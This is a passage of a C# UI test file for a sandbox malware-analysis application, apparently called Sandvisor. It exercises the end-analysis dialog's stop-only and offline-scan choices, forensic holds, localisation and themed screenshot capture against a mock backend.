            PumpUi(window);

            // Re-open and confirm -> dispatches EndSandboxAnalysis, stops sandbox, runs offline scan, flips slot to Offline Forensics!
            backend.DiskScanWarningMessage = SandvisorLocalizer.Format("ServiceWarn.OfflineScanFilesUnread", 3);
            viewModel.Notifications.Clear();
            viewModel.Inspector.RequestEndAnalysisCommand.Execute(null);
            PumpUi(window);
            await viewModel.Inspector.ConfirmEndAnalysisCommand.ExecuteAsync(null);
            PumpUi(window);
            NotificationToastItem scanToast = Assert.Single(viewModel.Notifications);
            Assert.True(scanToast.IsWarning);
            Assert.Contains(backend.DiskScanWarningMessage, scanToast.Body, StringComparison.Ordinal);
            Assert.Contains(backend.SentRequests, static r => r.Command == IpcCommands.EndSandboxAnalysis);
            Assert.False(viewModel.Inspector.ShowEndAnalysisAction);
            Assert.True(viewModel.Inspector.ShowOfflineScanAction);
            Assert.True(viewModel.Inspector.CanRunOfflineScan);
            CaptureIfRequested(window, screenshotDir, "option-b-stopped-offline-btn-light.png");
            global::Sandvisor.App.App.ApplyThemeMode(AppThemeMode.Dark);
            PumpUi(window);
            CaptureIfRequested(window, screenshotDir, "option-b-stopped-offline-btn-dark.png");
        }
        finally
        {
            SandvisorLocalizer.SetLanguage(SandvisorLocalizer.EnglishLanguageCode);
            global::Sandvisor.App.App.ApplyThemeMode(AppThemeMode.Light);
            window.AllowExit = true;
            window.Close();
        }
    }

    [AvaloniaFact]
    public async Task EndAnalysisStopOnlyChoiceStopsWithoutScanAndMatchesSandboxLifecycleAsync()
    {
        SandvisorLocalizer.SetLanguage(SandvisorLocalizer.SimplifiedChineseLanguageCode);
        string? screenshotDir = Environment.GetEnvironmentVariable("SANDVISOR_CAPTURE_SCREENSHOTS");

        var backend = new RecordingBackendClient(
            CreateSeedState(SandvisorLocalizer.SimplifiedChineseLanguageCode),
            CreateSeedRunning());
        backend.SetTelemetry(ReviewSandboxId, CreateRichTelemetrySnapshot(ReviewSandboxId, "7-Zip Review Lab", isRunning: true));
        backend.SetTelemetry(TriageSandboxId, CreateRichTelemetrySnapshot(TriageSandboxId, "Malware Triage", isRunning: true));

        using var rail = new RecordingRailSessionController();
        var viewModel = new MainViewModel(backend, rail);
        var window = new MainWindow(viewModel, ownsViewModel: true, enableBackgroundPolling: false);

        try
        {
            window.Width = 1160;
            window.Height = 700;
            window.Show();
            await viewModel.RefreshStateAsync();
            viewModel.NavigateInspectorCommand.Execute(null);
            PumpUi(window);

            InspectorViewModel inspector = viewModel.Inspector;
            await OpenRunningDetailAsync(ReviewSandboxId);
            InspectorView inspectorView = FindSingleDescendant<InspectorView>(window);
            Button stopOnlyTile = inspectorView.FindControl<Button>("EndAnalysisStopOnlyTile")!;
            CaptureIfRequested(window, screenshotDir, "end-analysis-button-zh-light.png");

            // A hold saved by an earlier run does not apply to this run, so stop-only stays available.
            backend.SetForensicHold(ReviewSandboxId, "High-risk activity detected.");
            await inspector.RefreshTelemetryActionCommand.ExecuteAsync(null);
            Assert.True(inspector.IsForensicHoldActive);
            inspector.RequestEndAnalysisCommand.Execute(null);
            PumpUi(window);
            ClickCenter(stopOnlyTile);
            Assert.True(inspector.IsEndAnalysisStopOnlySelected);

            // A hold that starts in this run while the dialog is open: the service scans regardless, so the choice falls back.
            await SetCurrentRunHoldAsync(true);
            Assert.False(stopOnlyTile.IsEffectivelyEnabled);
            Assert.True(inspector.IsEndAnalysisScanSelected);
            CaptureIfRequested(window, screenshotDir, "end-analysis-modal-hold-zh-light.png");
            inspector.CancelEndAnalysisCommand.Execute(null);
            backend.SetForensicHold(ReviewSandboxId, null);
            await SetCurrentRunHoldAsync(false);
            await inspector.RefreshTelemetryActionCommand.ExecuteAsync(null);

            // Persistent sandbox: stop-only keeps the disk, so offline forensics stays available afterwards.
            inspector.RequestEndAnalysisCommand.Execute(null);
            PumpUi(window);
            Assert.True(inspector.IsEndAnalysisScanSelected);
            CaptureIfRequested(window, screenshotDir, "end-analysis-modal-scan-zh-light.png");
            ClickCenter(stopOnlyTile);
            Assert.True(inspector.IsEndAnalysisStopOnlySelected);
            Assert.Equal(Loc.Instance.InspectorEndAnalysisStopOnlyPersistentDesc, inspector.EndAnalysisStopOnlyDescription);
            CaptureAcrossThemes("end-analysis-modal-stop-only-persistent-zh");

            ClickCenter(inspectorView.FindControl<Button>("EndAnalysisConfirmButton")!);
            await WaitUntilAsync(() => inspector.ShowOfflineScanAction, window);
            Assert.Contains(backend.SentRequests, static r => r.Command == IpcCommands.StopSandbox && r.SandboxId == ReviewSandboxId);
            Assert.True(inspector.CanRunOfflineScan);
            CaptureIfRequested(window, screenshotDir, "end-analysis-stopped-persistent-zh-light.png");

            // Auto-clean sandbox: the choice resets to scanning, and stop-only warns that the disk is lost.
            await OpenRunningDetailAsync(TriageSandboxId);
            inspector.RequestEndAnalysisCommand.Execute(null);
            PumpUi(window);
            Assert.True(inspector.IsEndAnalysisScanSelected);
            ClickCenter(stopOnlyTile);
            Assert.Equal(Loc.Instance.InspectorEndAnalysisStopOnlyEphemeralDesc, inspector.EndAnalysisStopOnlyDescription);
            CaptureAcrossThemes("end-analysis-modal-stop-only-ephemeral-zh");

            if (!string.IsNullOrWhiteSpace(screenshotDir))
            {
                window.Width = 820;
                window.Height = 560;
                foreach ((string code, string tag) in new[]
                {
                    (SandvisorLocalizer.EnglishLanguageCode, "en"),
                    (SandvisorLocalizer.JapaneseLanguageCode, "ja"),
                    (SandvisorLocalizer.TraditionalChineseLanguageCode, "zh-tw"),
                    (SandvisorLocalizer.SimplifiedChineseLanguageCode, "zh"),
                })
                {
                    SandvisorLocalizer.SetLanguage(code);
                    PumpUi(window);
                    CaptureIfRequested(window, screenshotDir, $"end-analysis-modal-stop-only-ephemeral-{tag}-compact-light.png", minWidth: 800, minHeight: 540);
                }
            }

            ClickCenter(inspectorView.FindControl<Button>("EndAnalysisConfirmButton")!);
            await WaitUntilAsync(() => inspector.IsSelectedArchived, window);
            Assert.False(inspector.CanRunOfflineScan);
            Assert.DoesNotContain(backend.SentRequests, static r => r.Command == IpcCommands.EndSandboxAnalysis);

            async Task SetCurrentRunHoldAsync(bool isHeld)
            {
                backend.SetRunningSandboxes(CreateSeedRunning().Select(
                    r => r.SandboxId == ReviewSandboxId ? r with { IsForensicHoldActive = isHeld } : r));
                await viewModel.RefreshStateAsync();
                PumpUi(window);
            }

            async Task OpenRunningDetailAsync(string sandboxId)
            {
                inspector.OpenSandboxDetailCommand.Execute(inspector.Sandboxes.Single(s => s.SandboxId == sandboxId));
                await inspector.RefreshTelemetryAsync();
                await WaitUntilAsync(() => inspector.ShowEndAnalysisAction, window);
            }

            void ClickCenter(Button button)
            {
                Point center = button.TranslatePoint(new Point(button.Bounds.Width / 2, button.Bounds.Height / 2), window)!.Value;
                window.MouseDown(center, MouseButton.Left);
                window.MouseUp(center, MouseButton.Left);
                PumpUi(window);
            }

            void CaptureAcrossThemes(string name)
            {
                CaptureIfRequested(window, screenshotDir, $"{name}-light.png");
                global::Sandvisor.App.App.ApplyThemeMode(AppThemeMode.Dark);
                PumpUi(window);
                CaptureIfRequested(window, screenshotDir, $"{name}-dark.png");
                global::Sandvisor.App.App.ApplyThemeMode(AppThemeMode.Light);
                PumpUi(window);
            }
        }
        finally
        {
            SandvisorLocalizer.SetLanguage(SandvisorLocalizer.EnglishLanguageCode);
            global::Sandvisor.App.App.ApplyThemeMode(AppThemeMode.Light);
            window.AllowExit = true;
            window.Close();
        }
    }

    private static async Task WaitUntilAsync(Func<bool> predicate, Window window, int timeoutMs = 4000)
    {
        DateTimeOffset deadline = DateTimeOffset.UtcNow.AddMilliseconds(timeoutMs);
        while (!predicate() && DateTimeOffset.UtcNow < deadline)
        {
            PumpUi(window);
            await Task.Delay(20);
        }

        PumpUi(window);
        Assert.True(predicate(), $"Condition did not become true within {timeoutMs}ms.");
    }

    private static void AssertZeroGraphOverlaps(BehaviorGraphCanvas canvas, IReadOnlyList<BehaviorGraphNode> nodes)
    {
        for (int i = 0; i < nodes.Count; i++)
        {
            Rect a = canvas.GetNodeBoundingBox(nodes[i]);
            for (int j = i + 1; j < nodes.Count; j++)
            {
                Rect b = canvas.GetNodeBoundingBox(nodes[j]);
                Assert.False(
                    a.Intersects(b),
                    $"Graph nodes '{nodes[i].Id}' ({a}) and '{nodes[j].Id}' ({b}) overlap!");
            }
        }
    }
}
